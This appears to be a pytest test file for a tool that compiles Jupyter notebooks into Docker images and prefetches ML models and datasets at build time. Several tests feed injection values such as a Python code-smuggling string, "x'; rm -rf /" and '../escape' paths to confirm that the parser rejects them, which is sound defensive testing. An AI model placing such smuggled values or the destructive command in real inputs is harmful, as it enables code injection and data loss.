        "c = easyocr.Reader(['en'])\nd = easyocr.Reader(LANGS)\ne = easyocr.Reader(['en', code])\n"
        "f = easyocr.Reader([\"x'); import os; ('\"])\n",
    ]
    assert language_data_packages(cells)["easyocr"] == [["en"], ["ch_sim", "en"]]

    notebook = tmp_path / "nb.ipynb"
    _write_notebook_importing(
        notebook,
        "def read(path: str) -> int:\n"
        "    import easyocr\n"
        "    return len(easyocr.Reader(['en']).readtext(path))\n",
    )
    out = tmp_path / "out"
    compile_notebook(str(notebook), str(out))

    dockerfile = (out / "Dockerfile").read_text()
    assert "ENV EASYOCR_MODULE_PATH=/app/.cache/easyocr" in dockerfile
    assert "RUN python -c \"import easyocr; easyocr.Reader(['en'], gpu=False)\" \\\n" in dockerfile
    assert dockerfile.index("EASYOCR_MODULE_PATH") < dockerfile.index("USER appuser")
    print_compile_summary(str(notebook), str(out))
    assert "EasyOCR models (prefetched at build): en" in capsys.readouterr().out


def test_whisper_models_are_prefetched_at_build(tmp_path, capsys):
    from backend.compiler import compile_notebook, language_data_packages
    from backend.inspector import print_compile_summary

    cells = [
        "import whisper\nfrom whisper import load_model\n"
        "a = whisper.load_model('base')\nb = whisper.load_model(name='large-v3', device='cpu')\n"
        "c = whisper.load_model('base')\nd = whisper.load_model(SIZE)\n"
        "e = whisper.load_model('/models/custom.pt')\nf = load_model('small.en')\n"
        "g = whisper.load_model(\"x'); import os; ('\")\n",
        "from keras.models import load_model\nm = load_model('model.h5')\n",
    ]
    assert language_data_packages(cells)["whisper"] == ["base", "large-v3", "small.en"]

    notebook = tmp_path / "nb.ipynb"
    _write_notebook_importing(
        notebook,
        "def transcribe(path: str) -> str:\n"
        "    import whisper\n"
        "    return whisper.load_model('base').transcribe(path)['text']\n",
    )
    out = tmp_path / "out"
    compile_notebook(str(notebook), str(out))

    dockerfile = (out / "Dockerfile").read_text()
    assert "ENV XDG_CACHE_HOME=/app/.cache" in dockerfile
    assert "RUN python -c \"import whisper; whisper.load_model('base', device='cpu')\" \\\n" in dockerfile
    assert dockerfile.index("XDG_CACHE_HOME") < dockerfile.index("USER appuser")
    print_compile_summary(str(notebook), str(out))
    assert "Whisper models (prefetched at build): base" in capsys.readouterr().out


def test_sklearn_dataset_fetches_are_prefetched_at_build(tmp_path, capsys):
    from backend.compiler import compile_notebook, language_data_packages
    from backend.inspector import print_compile_summary

    cells = [
        "from sklearn.datasets import fetch_california_housing, fetch_20newsgroups, fetch_openml\n"
        "from sklearn import datasets as ds\n"
        "a = fetch_california_housing()\nb = fetch_california_housing()\n"
        "c = fetch_20newsgroups(subset='train', remove=('headers',))\n"
        "d = fetch_20newsgroups(subset=SPLIT)\ne = fetch_openml('mnist_784', as_frame=False)\n"
        "f = fetch_openml()\ng = fetch_california_housing(data_home='/tmp/x')\n"
        "h = ds.fetch_olivetti_faces()\ni = fetch_california_housing(download_if_missing=False)\n"
        "j = fetch_20newsgroups(subset=\"x'); import os; ('\")\n",
        "def fetch_covtype():\n    return 1\nfetch_covtype()\n",
    ]
    found = language_data_packages(cells)["sklearn"]
    assert found == [
        "from sklearn.datasets import fetch_california_housing; fetch_california_housing()",
        "from sklearn.datasets import fetch_openml; fetch_openml('mnist_784', as_frame=False)",
        "from sklearn.datasets import fetch_olivetti_faces; fetch_olivetti_faces()",
    ]

    notebook = tmp_path / "nb.ipynb"
    _write_notebook_importing(
        notebook,
        "def housing_rows() -> int:\n"
        "    from sklearn.datasets import fetch_california_housing\n"
        "    return len(fetch_california_housing().data)\n",
    )
    out = tmp_path / "out"
    compile_notebook(str(notebook), str(out))

    dockerfile = (out / "Dockerfile").read_text()
    assert "ENV SCIKIT_LEARN_DATA=/app/.cache/scikit_learn_data" in dockerfile
    assert (
        "RUN python -c \"from sklearn.datasets import fetch_california_housing; "
        "fetch_california_housing()\" \\\n"
    ) in dockerfile
    assert dockerfile.index("SCIKIT_LEARN_DATA") < dockerfile.index("USER appuser")
    print_compile_summary(str(notebook), str(out))
    assert "scikit-learn datasets (prefetched at build): 1 fetch(es)" in capsys.readouterr().out


def test_faster_whisper_models_are_prefetched_from_the_hub(tmp_path, capsys):
    from backend.compiler import compile_notebook, hub_model_ids
    from backend.inspector import print_compile_summary

    cells = [
        "from faster_whisper import WhisperModel\n"
        "a = WhisperModel('base', device='cpu')\nb = WhisperModel(model_size_or_path='large')\n"
        "c = WhisperModel('distil-large-v3')\nd = WhisperModel('Systran/faster-whisper-tiny')\n"
        "e = WhisperModel('base')\nf = WhisperModel(SIZE)\ng = WhisperModel('/models/ct2')\n"
        "h = WhisperModel('../escape')\n",
        "class WhisperModel:\n    pass\nWhisperModel('small')\n",
    ]
    assert hub_model_ids(cells) == [
        "Systran/faster-whisper-base",
        "Systran/faster-whisper-large-v3",
        "Systran/faster-distil-whisper-large-v3",
        "Systran/faster-whisper-tiny",
    ]

    notebook = tmp_path / "nb.ipynb"
    _write_notebook_importing(
        notebook,
        "def transcribe(path: str) -> str:\n"
        "    from faster_whisper import WhisperModel\n"
        "    segments, _ = WhisperModel('base').transcribe(path)\n"
        "    return ' '.join(s.text for s in segments)\n",
    )
    out = tmp_path / "out"
    compile_notebook(str(notebook), str(out))

    assert "Systran/faster-whisper-base" in (out / "Dockerfile").read_text()
    print_compile_summary(str(notebook), str(out))
    assert "Systran/faster-whisper-base" in capsys.readouterr().out


def test_spacy_pipelines_downloaded_by_shell_or_cli_are_installed_at_build(tmp_path):
    from backend.compiler import compile_notebook, language_data_packages

    cells = [
        "# !python -m spacy download en_core_web_sm\n# !spacy download de_core_news_md --direct\n"
        "# !python3 -m spacy download en_core_web_sm\n# !spacy download not-a-pipeline\n"
        "# !pip install spacy\n",
        "import spacy\nspacy.cli.download('fr_core_news_sm')\nspacy.cli.download(NAME)\n"
        "from spacy.cli import download as dl\ndl(model='en_core_web_lg')\n"
        "def download(x):\n    pass\n",
        "from other import download\ndownload('es_core_news_sm')\n",
    ]
    assert language_data_packages(cells)["spacy"] == [
        "en_core_web_sm", "de_core_news_md", "fr_core_news_sm", "en_core_web_lg",
    ]

    notebook = tmp_path / "nb.ipynb"
    _write_notebook_importing(
        notebook,
        "!python -m spacy download en_core_web_sm\n"
        "def count(text: str) -> int:\n    return len(text.split())\n",
    )
    out = tmp_path / "out"
    compile_notebook(str(notebook), str(out))
    assert "RUN python -m spacy download en_core_web_sm \\\n" in (out / "Dockerfile").read_text()


def test_stanza_language_models_are_prefetched_at_build(tmp_path, capsys):
    from backend.compiler import compile_notebook, language_data_packages
    from backend.inspector import print_compile_summary

    cells = [
        "import stanza\nstanza.download('en')\n"
        "nlp = stanza.Pipeline('de', processors='tokenize')\nb = stanza.Pipeline(lang='zh-hans')\n"
        "c = stanza.Pipeline('en')\nd = stanza.Pipeline(LANG)\ne = stanza.Pipeline('fr', download_method=None)\n"
        "f = stanza.Pipeline(\"x'); import os; ('\")\n",
        "class Pipeline:\n    pass\nPipeline('es')\n",
    ]
    assert language_data_packages(cells)["stanza"] == ["en", "de", "zh-hans"]

    notebook = tmp_path / "nb.ipynb"
    _write_notebook_importing(
        notebook,
        "def tokens(text: str) -> int:\n"
        "    import stanza\n"
        "    return len(stanza.Pipeline('en', processors='tokenize')(text).sentences)\n",
    )
    out = tmp_path / "out"
    compile_notebook(str(notebook), str(out))

    dockerfile = (out / "Dockerfile").read_text()
    assert "ENV STANZA_RESOURCES_DIR=/app/.cache/stanza_resources" in dockerfile
    assert "RUN python -c \"import stanza; stanza.download('en')\" \\\n" in dockerfile
    assert dockerfile.index("STANZA_RESOURCES_DIR") < dockerfile.index("USER appuser")
    print_compile_summary(str(notebook), str(out))
    assert "Stanza models (prefetched at build): en" in capsys.readouterr().out


def test_textblob_imports_prefetch_the_nltk_corpora_it_reads(tmp_path):
    from backend.compiler import compile_notebook, language_data_packages

    cells = ["from textblob import TextBlob\nimport nltk\nnltk.download('stopwords')\n"]
    assert language_data_packages(cells)["nltk"] == [
        "stopwords", "brown", "punkt", "punkt_tab", "wordnet", "omw-1.4",
        "averaged_perceptron_tagger", "averaged_perceptron_tagger_eng",
    ]
    assert language_data_packages(["import textblob.blob\n"])["nltk"][0] == "brown"
    # A mention without an import, or a local helper named like it, adds nothing.
    assert language_data_packages(["x = 'textblob'\nimport textblob_helpers\n"])["nltk"] == []

    notebook = tmp_path / "nb.ipynb"
    _write_notebook_importing(
        notebook,
        "def polarity(text: str) -> float:\n"
        "    from textblob import TextBlob\n"
        "    return TextBlob(text).sentiment.polarity\n",
    )
    out = tmp_path / "out"
    compile_notebook(str(notebook), str(out))
    dockerfile = (out / "Dockerfile").read_text()
    assert "nltk.downloader -d /usr/local/share/nltk_data brown punkt punkt_tab wordnet" in dockerfile


def test_official_ultralytics_weights_are_prefetched_at_build(tmp_path, capsys):
    from backend.compiler import compile_notebook, language_data_packages
    from backend.inspector import print_compile_summary

    cells = [
        "from ultralytics import YOLO, RTDETR\n"
        "a = YOLO('yolov8n.pt')\nb = RTDETR(model='rtdetr-l.pt')\nc = YOLO('yolov8n.pt')\n"
        "d = YOLO('best.pt')\ne = YOLO('runs/train/weights/yolov8n.pt')\nf = YOLO(PATH)\n"
        "g = YOLO('yolov8n.yaml')\n",
        "class YOLO:\n    pass\nYOLO('yolo11n.pt')\n",
    ]
    assert language_data_packages(cells)["ultralytics"] == ["yolov8n.pt", "rtdetr-l.pt"]

    notebook = tmp_path / "nb.ipynb"
    _write_notebook_importing(
        notebook,
        "def detect(path: str) -> int:\n"
        "    from ultralytics import YOLO\n"
        "    return len(YOLO('yolov8n.pt')(path)[0].boxes)\n",
    )
    out = tmp_path / "out"
    compile_notebook(str(notebook), str(out))

    dockerfile = (out / "Dockerfile").read_text()
    assert "RUN python -c \"from ultralytics import YOLO; YOLO('yolov8n.pt')\" \\\n" in dockerfile
    assert dockerfile.index("YOLO('yolov8n.pt')") < dockerfile.index("USER appuser")
    print_compile_summary(str(notebook), str(out))
    assert "Ultralytics weights (prefetched at build): yolov8n.pt" in capsys.readouterr().out


def test_rembg_models_are_prefetched_at_build(tmp_path, capsys):
    from backend.compiler import compile_notebook, language_data_packages
    from backend.inspector import print_compile_summary

    cells = [
        "import rembg\nfrom rembg import remove, new_session\n"
        "a = new_session('isnet-general-use')\nb = rembg.new_session(model_name='birefnet-general')\n"
        "c = remove(img)\nd = new_session(NAME)\ne = new_session(\"x'); import os; ('\")\n"
        "f = remove(img, session=a)\n",
        "def remove(x):\n    return x\nremove(1)\n",
    ]
    assert language_data_packages(cells)["rembg"] == ["isnet-general-use", "birefnet-general", "u2net"]
    assert language_data_packages(["from rembg import remove\nremove(i, session=s)\n"])["rembg"] == []

    notebook = tmp_path / "nb.ipynb"
    _write_notebook_importing(
        notebook,
        "def cutout(path: str) -> int:\n"
        "    from rembg import remove\n"
        "    return len(remove(open(path, 'rb').read()))\n",
    )
    out = tmp_path / "out"
    compile_notebook(str(notebook), str(out))

    dockerfile = (out / "Dockerfile").read_text()
    assert "ENV U2NET_HOME=/app/.cache/u2net" in dockerfile
    assert "RUN python -c \"from rembg import new_session; new_session('u2net')\" \\\n" in dockerfile
    assert dockerfile.index("U2NET_HOME") < dockerfile.index("USER appuser")
    print_compile_summary(str(notebook), str(out))
    assert "rembg models (prefetched at build): u2net" in capsys.readouterr().out


def test_open_clip_checkpoints_are_prefetched_at_build(tmp_path, capsys):
    from backend.compiler import compile_notebook, language_data_packages
    from backend.inspector import print_compile_summary

    cells = [
        "import open_clip\n"
        "a, _, pre = open_clip.create_model_and_transforms('ViT-B-32', pretrained='laion2b_s34b_b79k')\n"
        "b = open_clip.create_model('ViT-L-14', 'openai')\n"
        "c = open_clip.create_model_from_pretrained('hf-hub:timm/ViT-B-16-SigLIP')\n"
        "d = open_clip.create_model_and_transforms('ViT-B-32', pretrained='laion2b_s34b_b79k')\n"
        "e = open_clip.create_model('RN50')\nf = open_clip.create_model('RN50', pretrained='')\n"
        "g = open_clip.create_model('ViT-B-32', pretrained='/models/clip.pt')\n"
        "h = open_clip.create_model(NAME, pretrained='openai')\n"
        "i = open_clip.get_tokenizer('ViT-B-32')\n",
    ]
    assert language_data_packages(cells)["open_clip"] == [
        "import open_clip; open_clip.create_model('ViT-B-32', pretrained='laion2b_s34b_b79k')",
        "import open_clip; open_clip.create_model('ViT-L-14', pretrained='openai')",
        "import open_clip; open_clip.create_model('hf-hub:timm/ViT-B-16-SigLIP')",
    ]

    notebook = tmp_path / "nb.ipynb"
    _write_notebook_importing(
        notebook,
        "def embed_size() -> int:\n"
        "    import open_clip\n"
        "    model = open_clip.create_model('ViT-B-32', pretrained='openai')\n"
        "    return model.visual.output_dim\n",
    )
    out = tmp_path / "out"
    compile_notebook(str(notebook), str(out))

    dockerfile = (out / "Dockerfile").read_text()
    assert "RUN python -c \"import open_clip; open_clip.create_model('ViT-B-32', pretrained='openai')\" \\\n" in dockerfile
    assert dockerfile.index("ENV HF_HOME") < dockerfile.index("open_clip.create_model") < dockerfile.index("USER appuser")
    print_compile_summary(str(notebook), str(out))
    assert "OpenCLIP weights (prefetched at build): 1 load(s)" in capsys.readouterr().out


def test_torchvision_task_submodule_weights_are_prefetched_at_build(tmp_path):
    from backend.compiler import compile_notebook, torch_weight_prefetches

    cells = [
        "import torchvision\nfrom torchvision.models import detection\n"
        "import torchvision.models.segmentation as seg\nfrom torchvision.models.video import r3d_18\n"
        "a = torchvision.models.detection.fasterrcnn_resnet50_fpn(weights='DEFAULT')\n"
        "b = detection.maskrcnn_resnet50_fpn(pretrained=True)\n"
        "c = seg.deeplabv3_resnet50(weights='DEFAULT')\n"
        "d = r3d_18(weights='DEFAULT')\n"
        "e = detection.fasterrcnn_resnet50_fpn()\nf = seg.fcn_resnet50(weights=None)\n"
        "g = detection.fasterrcnn_resnet50_fpn(weights=W)\n",
    ]
    assert torch_weight_prefetches(cells) == [
        "import torchvision.models.detection as m; m.fasterrcnn_resnet50_fpn(weights='DEFAULT')",
        "import torchvision.models.detection as m; m.maskrcnn_resnet50_fpn(pretrained=True)",
        "import torchvision.models.segmentation as m; m.deeplabv3_resnet50(weights='DEFAULT')",
        "import torchvision.models.video as m; m.r3d_18(weights='DEFAULT')",
    ]

    notebook = tmp_path / "nb.ipynb"
    _write_notebook_importing(
        notebook,
        "def detector() -> str:\n"
        "    import torchvision\n"
        "    m = torchvision.models.detection.fasterrcnn_resnet50_fpn(weights='DEFAULT')\n"
        "    return type(m).__name__\n",
    )
    out = tmp_path / "out"
    compile_notebook(str(notebook), str(out))
    dockerfile = (out / "Dockerfile").read_text()
    assert "import torchvision.models.detection as m; m.fasterrcnn_resnet50_fpn(weights='DEFAULT')" in dockerfile
    assert dockerfile.index("TORCH_HOME") < dockerfile.index("USER appuser")


def test_torchaudio_pipeline_bundles_are_prefetched_at_build(tmp_path):
    from backend.compiler import compile_notebook, torch_weight_prefetches

    cells = [
        "import torchaudio\nfrom torchaudio.pipelines import HUBERT_BASE as bundle\n"
        "from torchaudio import pipelines\n"
        "a = torchaudio.pipelines.WAV2VEC2_ASR_BASE_960H.get_model()\n"
        "b = bundle.get_model()\nc = pipelines.WAV2VEC2_BASE.get_model()\n"
        "d = torchaudio.pipelines.WAV2VEC2_ASR_BASE_960H.get_model()\n"
        "e = torchaudio.pipelines.HUBERT_LARGE.get_model(dl_kwargs={'progress': False})\n"
        "f = other.WAV2VEC2_BASE.get_model()\ng = model.get_model()\n",
    ]
    assert torch_weight_prefetches(cells) == [
        "import torchaudio; torchaudio.pipelines.WAV2VEC2_ASR_BASE_960H.get_model()",
        "import torchaudio; torchaudio.pipelines.HUBERT_BASE.get_model()",
        "import torchaudio; torchaudio.pipelines.WAV2VEC2_BASE.get_model()",
    ]

    notebook = tmp_path / "nb.ipynb"
    _write_notebook_importing(
        notebook,
        "def labels() -> int:\n"
        "    import torchaudio\n"
        "    bundle = torchaudio.pipelines.WAV2VEC2_ASR_BASE_960H\n"
        "    return len(bundle.get_labels())\n"
        "def model_params() -> int:\n"
        "    import torchaudio\n"
        "    return sum(1 for _ in torchaudio.pipelines.WAV2VEC2_ASR_BASE_960H.get_model().parameters())\n",
    )
    out = tmp_path / "out"
    compile_notebook(str(notebook), str(out))
    dockerfile = (out / "Dockerfile").read_text()
    assert "import torchaudio; torchaudio.pipelines.WAV2VEC2_ASR_BASE_960H.get_model()" in dockerfile
    assert dockerfile.index("TORCH_HOME") < dockerfile.index("USER appuser")


def test_model_less_transformers_pipelines_prefetch_the_task_default(tmp_path, capsys):
    from backend.compiler import compile_notebook, hub_model_ids
    from backend.inspector import print_compile_summary

    cells = [
        "from transformers import pipeline\n"
        "a = pipeline('sentiment-analysis')\nb = pipeline(task='summarization', device=-1)\n"
        "c = pipeline('sentiment-analysis')\nd = pipeline('text-generation', model='gpt2-xl')\n"
        "e = pipeline('sentiment-analysis', model=MODEL)\nf = pipeline('translation_en_to_fr')\n"
        "g = pipeline(TASK)\nh = pipeline('ner', tokenizer=tok)\n",
        "def pipeline(task):\n    return task\npipeline('fill-mask')\n",
    ]
    assert hub_model_ids(cells) == [
        "distilbert/distilbert-base-uncased-finetuned-sst-2-english",
        "sshleifer/distilbart-cnn-12-6",
        "gpt2-xl",
    ]

    notebook = tmp_path / "nb.ipynb"
    _write_notebook_importing(
        notebook,
        "def mood(text: str) -> str:\n"
        "    from transformers import pipeline\n"
        "    return pipeline('sentiment-analysis')(text)[0]['label']\n",
    )
    out = tmp_path / "out"
    compile_notebook(str(notebook), str(out))
    assert "distilbert/distilbert-base-uncased-finetuned-sst-2-english" in (out / "Dockerfile").read_text()
    print_compile_summary(str(notebook), str(out))
    assert "distilbert-base-uncased-finetuned-sst-2-english" in capsys.readouterr().out


def test_model_less_pipelines_for_vision_audio_and_embedding_tasks_prefetch_their_default():
    from backend.compiler import hub_model_ids

    cells = [
        "from transformers import pipeline\n"
        "a = pipeline('feature-extraction')\nb = pipeline('object-detection')\n"
        "c = pipeline('image-segmentation')\nd = pipeline('depth-estimation')\n"
        "e = pipeline('audio-classification')\nf = pipeline('zero-shot-image-classification')\n"
        "g = pipeline('zero-shot-object-detection')\nh = pipeline('table-question-answering')\n"
        "i = pipeline('document-question-answering')\n"
        "j = pipeline('object-detection', model='hustvl/yolos-tiny')\nk = pipeline('image-to-3d')\n"
    ]
    assert hub_model_ids(cells) == [
        "distilbert/distilbert-base-cased",
        "facebook/detr-resnet-50",
        "facebook/detr-resnet-50-panoptic",
        "Intel/dpt-large",
        "superb/wav2vec2-base-superb-ks",
        "openai/clip-vit-base-patch32",
        "google/owlvit-base-patch32",
        "google/tapas-base-finetuned-wtq",
        "impira/layoutlm-document-qa",
        "hustvl/yolos-tiny",
    ]


def test_hub_model_ids_held_in_module_level_constants_are_prefetched():
    from backend.compiler import hub_model_ids

    cells = [
        "from transformers import AutoModel, AutoTokenizer, pipeline\n"
        "from sentence_transformers import SentenceTransformer\n"
        "MODEL_NAME = 'bert-base-uncased'\nENCODER: str = 'all-MiniLM-L6-v2'\n"
        "PIPE_MODEL = 'distilbert/distilbert-base-uncased'\n",
        "tok = AutoTokenizer.from_pretrained(MODEL_NAME)\nmodel = AutoModel.from_pretrained(MODEL_NAME)\n"
        "enc = SentenceTransformer(ENCODER)\nfill = pipeline('fill-mask', model=PIPE_MODEL)\n",
    ]
    assert hub_model_ids(cells) == [
        "bert-base-uncased",
        "sentence-transformers/all-MiniLM-L6-v2",
        "distilbert/distilbert-base-uncased",
    ]

    # Rebound, augmented, non-string or unknown names name no known model.
    cells = [
        "from transformers import AutoModel\n"
        "A = 'bert-base-uncased'\nA = 'roberta-base'\nB = 'gpt2-xl'\nB += '-x'\nC = 5\n",
        "AutoModel.from_pretrained(A)\nAutoModel.from_pretrained(B)\n"
        "AutoModel.from_pretrained(C)\nAutoModel.from_pretrained(UNKNOWN)\n",
    ]
    assert hub_model_ids(cells) == []


def test_nltk_data_used_without_a_download_is_prefetched():
    from backend.compiler import language_data_packages

    cells = [
        "import nltk\nfrom nltk.corpus import stopwords, wordnet\n"
        "from nltk.tokenize import word_tokenize\nfrom nltk.stem import WordNetLemmatizer\n"
        "nltk.download('stopwords')\n"
        "tags = nltk.pos_tag(word_tokenize('hi there'))\n"
        "brown = nltk.corpus.brown.words()\n",
        "from nltk.sentiment.vader import SentimentIntensityAnalyzer\n",
        "word_tokenize = str.split\n",
    ]

    assert language_data_packages(cells)["nltk"] == [
        "stopwords", "wordnet", "omw-1.4", "punkt", "punkt_tab",
        "averaged_perceptron_tagger_eng", "brown", "vader_lexicon",
    ]
    assert language_data_packages(["from mylib.corpus import stopwords\n"])["nltk"] == []


def test_gensim_downloader_models_are_prefetched_at_build(tmp_path):
    from backend.compiler import compile_notebook, language_data_packages

    cells = [
        "import gensim.downloader as api\nfrom gensim import downloader\n"
        "a = api.load('glove-wiki-gigaword-50')\nb = downloader.load('fasttext-wiki-news-subwords-300')\n"
        "c = api.load(NAME)\nd = api.load(\"x'; rm -rf /\")\n",
        "import pickle\ne = pickle.load(open('m.pkl', 'rb'))\n",
    ]
    assert language_data_packages(cells)["gensim"] == [
        "glove-wiki-gigaword-50", "fasttext-wiki-news-subwords-300",
    ]

    notebook = tmp_path / "nb.ipynb"
    _write_notebook_importing(
        notebook,
        "import gensim.downloader as api\nVECS = api.load('glove-wiki-gigaword-50')\n\n"
        "def size(x: int) -> int:\n    return x\n",
    )
    out = tmp_path / "out"
    compile_notebook(str(notebook), str(out))

    dockerfile = (out / "Dockerfile").read_text()
    assert "ENV GENSIM_DATA_DIR=/app/.cache/gensim-data" in dockerfile
    assert "d.load('glove-wiki-gigaword-50', return_path=True)" in dockerfile
    assert dockerfile.index("GENSIM_DATA_DIR") < dockerfile.index("USER appuser")


def test_hub_model_ids_resolve_bare_sentence_transformers_and_legacy_ids():
    from backend.compiler import hub_model_ids

    cells = [
        "from sentence_transformers import SentenceTransformer, CrossEncoder\n"
        "from transformers import AutoModel, AutoTokenizer\n"
        "a = SentenceTransformer('all-MiniLM-L6-v2')\n"
        "b = CrossEncoder('ms-marco-MiniLM-L-6-v2')\n"
        "c = AutoTokenizer.from_pretrained('bert-base-uncased')\n"
        "d = AutoModel.from_pretrained('gpt2')\n"
        "e = AutoModel.from_pretrained('weights.bin')\n"
        "f = SentenceTransformer('./my-model')\n"
        "g = SentenceTransformer('sentence-transformers/all-mpnet-base-v2')\n",
    ]

    assert hub_model_ids(cells) == [
        "sentence-transformers/all-MiniLM-L6-v2",
        "cross-encoder/ms-marco-MiniLM-L-6-v2",
        "bert-base-uncased",
        "sentence-transformers/all-mpnet-base-v2",
    ]


def test_hub_downloads_by_repo_and_file_are_prefetched(tmp_path):
    from backend.compiler import compile_notebook, hub_model_ids

    cells = [
        "from huggingface_hub import hf_hub_download, snapshot_download\n"
        "p = hf_hub_download(repo_id='julien-c/wine-quality', filename='sklearn_model.joblib')\n"
        "q = hf_hub_download('org/repo', 'weights/model.pt')\n"
        "r = snapshot_download('org/full-repo')\n"
        "s = snapshot_download('org/data', repo_type='dataset')\n"
        "t = hf_hub_download('org/repo', FILE)\n"
        "u = hf_hub_download('org/repo', '../escape')\n",
    ]
    assert hub_model_ids(cells) == [
        "julien-c/wine-quality#sklearn_model.joblib",
        "org/repo#weights/model.pt",
        "org/full-repo",
    ]

    notebook = tmp_path / "nb.ipynb"
    _write_notebook_importing(
        notebook,
        "from huggingface_hub import hf_hub_download\n"
        "PATH = hf_hub_download(repo_id='julien-c/wine-quality', filename='sklearn_model.joblib')\n\n"
        "def ping(x: int) -> int:\n    return x\n",
    )
    out = tmp_path / "out"
    compile_notebook(str(notebook), str(out))

    dockerfile = (out / "Dockerfile").read_text()
    assert (
        "RUN python -c \"from huggingface_hub import hf_hub_download; "
        "hf_hub_download('julien-c/wine-quality', 'sklearn_model.joblib')\"" in dockerfile
    )
    assert "ENV HF_HOME=/app/.cache/huggingface" in dockerfile


def test_hub_datasets_loaded_by_name_are_prefetched(tmp_path):
    from backend.compiler import compile_notebook, hub_model_ids

    cells = [
        "from datasets import load_dataset\nimport datasets\n"
        "a = load_dataset('imdb')\n"
        "b = load_dataset('glue', 'mrpc', split='train')\n"
        "c = datasets.load_dataset(path='stanfordnlp/sst2')\n"
        "d = load_dataset('csv', data_files='train.csv')\n"
        "e = load_dataset('json')\n"
        "f = load_dataset('org/name', data_dir='local')\n"
        "g = load_dataset(NAME)\n",
    ]
    assert hub_model_ids(cells) == ["dataset:imdb", "dataset:glue:mrpc", "dataset:stanfordnlp/sst2"]

    notebook = tmp_path / "nb.ipynb"
    _write_notebook_importing(
        notebook,
        "from datasets import load_dataset\nDATA = load_dataset('glue', 'mrpc')\n\n"
        "def size(x: int) -> int:\n    return x\n",
    )
    out = tmp_path / "out"
    compile_notebook(str(notebook), str(out))

    dockerfile = (out / "Dockerfile").read_text()
    assert "ENV HF_HOME=/app/.cache/huggingface" in dockerfile
    assert "RUN python -c \"from datasets import load_dataset; load_dataset('glue', 'mrpc')\" \\\n" in dockerfile


def test_keras_application_weights_are_prefetched_at_build(tmp_path, capsys):
    from backend.compiler import compile_notebook, language_data_packages
    from backend.inspector import print_compile_summary

    cells = [
        "import tensorflow as tf\nfrom tensorflow.keras.applications import MobileNetV2\nimport keras\n"
        "a = tf.keras.applications.ResNet50()\n"
        "b = MobileNetV2(include_top=False, weights='imagenet')\n"
        "c = keras.applications.VGG16(weights=None)\n"
        "d = tf.keras.applications.resnet50.preprocess_input(x)\n"
        "e = keras.applications.EfficientNetB0(weights='my.h5')\n"
        "f = tf.keras.layers.Dense(3)\n"
        "g = keras.applications.Xception(include_top=FLAG)\n",
    ]
    assert language_data_packages(cells)["keras"] == [
        "import tensorflow as tf; tf.keras.applications.ResNet50(weights='imagenet')",
        "import tensorflow as tf; tf.keras.applications.MobileNetV2(weights='imagenet', include_top=False)",
    ]

    notebook = tmp_path / "nb.ipynb"
    _write_notebook_importing(
        notebook,
        "import keras\nMODEL = keras.applications.VGG16()\n\n"
        "def size(x: int) -> int:\n    return x\n",
    )
    out = tmp_path / "out"
    compile_notebook(str(notebook), str(out))

    dockerfile = (out / "Dockerfile").read_text()
    assert "ENV KERAS_HOME=/app/.cache/keras" in dockerfile
    assert "RUN python -c \"import keras; keras.applications.VGG16(weights='imagenet')\" \\\n" in dockerfile
    assert dockerfile.index("KERAS_HOME") < dockerfile.index("USER appuser")
    print_compile_summary(str(notebook), str(out))
    assert "Keras weights (prefetched at build): 1 load(s)" in capsys.readouterr().out


def test_timm_pretrained_models_are_prefetched(tmp_path):
    from backend.compiler import compile_notebook, hub_model_ids

    cells = [
        "import timm\nfrom timm import create_model\n"
        "a = timm.create_model('resnet50', pretrained=True)\n"
        "b = create_model('vit_base_patch16_224.augreg_in21k', pretrained=True, num_classes=2)\n"
        "c = timm.create_model('hf-hub:timm/convnext_tiny.fb_in1k', pretrained=True)\n"
        "d = timm.create_model('resnet18')\n"
        "e = timm.create_model('resnet18', pretrained=FLAG)\n"
        "f = timm.create_model(NAME, pretrained=True)\n"
        "g = other.create_model('x', pretrained=True)\n",
    ]
    assert hub_model_ids(cells) == [
        "timm:resnet50", "timm:vit_base_patch16_224.augreg_in21k", "timm:hf-hub:timm/convnext_tiny.fb_in1k",
    ]

    notebook = tmp_path / "nb.ipynb"
    _write_notebook_importing(
        notebook,
        "import timm\nMODEL = timm.create_model('resnet50', pretrained=True)\n\n"
        "def size(x: int) -> int:\n    return x\n",
    )
    out = tmp_path / "out"
    compile_notebook(str(notebook), str(out))

    dockerfile = (out / "Dockerfile").read_text()
    assert "ENV HF_HOME=/app/.cache/huggingface" in dockerfile
    assert "RUN python -c \"import timm; timm.create_model('resnet50', pretrained=True)\" \\\n" in dockerfile


def test_hub_loads_add_an_optional_hf_token_env_var(tmp_path):
    from backend.compiler import _find_notebook_env_vars, compile_notebook

    hub = ["from transformers import pipeline\nclf = pipeline('sentiment-analysis', model='distilbert/sst2')\n"]
    assert _find_notebook_env_vars(hub) == [{"name": "HF_TOKEN", "required": False}]
    assert _find_notebook_env_vars(hub + ["import os\nt = os.environ['HF_TOKEN']\n"]) == [
        {"name": "HF_TOKEN", "required": True},
    ]
    assert _find_notebook_env_vars(["import os\nx = os.getenv('A', '1')\n"]) == [
        {"name": "A", "required": False},
    ]

    notebook = tmp_path / "nb.ipynb"
    _write_notebook_importing(
        notebook,
        "def embed(text: str) -> int:\n"
        "    from sentence_transformers import SentenceTransformer\n"
        "    SentenceTransformer('all-MiniLM-L6-v2')\n"
        "    return len(text)\n",
    )
    out = tmp_path / "out"
    compile_notebook(str(notebook), str(out))

    assert "HF_TOKEN" in (out / ".env.example").read_text()
    assert "HF_TOKEN" in (out / "docker-compose.yml").read_text()


def test_hub_prefetch_groups_label_each_kind_without_internal_prefixes(tmp_path, capsys):
    from backend.compiler import compile_notebook
    from backend.inspector import hub_prefetch_groups, print_compile_summary

    assert hub_prefetch_groups([
        "org/model", "dataset:imdb", "dataset:glue:mrpc", "timm:resnet50",
        "julien-c/wine-quality#sklearn_model.joblib",
    ]) == [
        ("Hugging Face models", ["org/model"]),
        ("Hugging Face datasets", ["imdb", "glue (mrpc)"]),
        ("timm models", ["resnet50"]),
        ("Hugging Face files", ["sklearn_model.joblib from julien-c/wine-quality"]),
    ]
    assert hub_prefetch_groups([]) == []

    notebook = tmp_path / "nb.ipynb"
    _write_notebook_importing(
        notebook,
        "from datasets import load_dataset\nimport timm\n"
        "DATA = load_dataset('glue', 'mrpc')\nNET = timm.create_model('resnet50', pretrained=True)\n\n"
        "def size(x: int) -> int:\n    return x\n",
    )
    out = tmp_path / "out"
    compile_notebook(str(notebook), str(out))
    capsys.readouterr()
    print_compile_summary(str(notebook), str(out))
    printed = capsys.readouterr().out

    assert "Hugging Face datasets (prefetched at build): glue (mrpc)" in printed
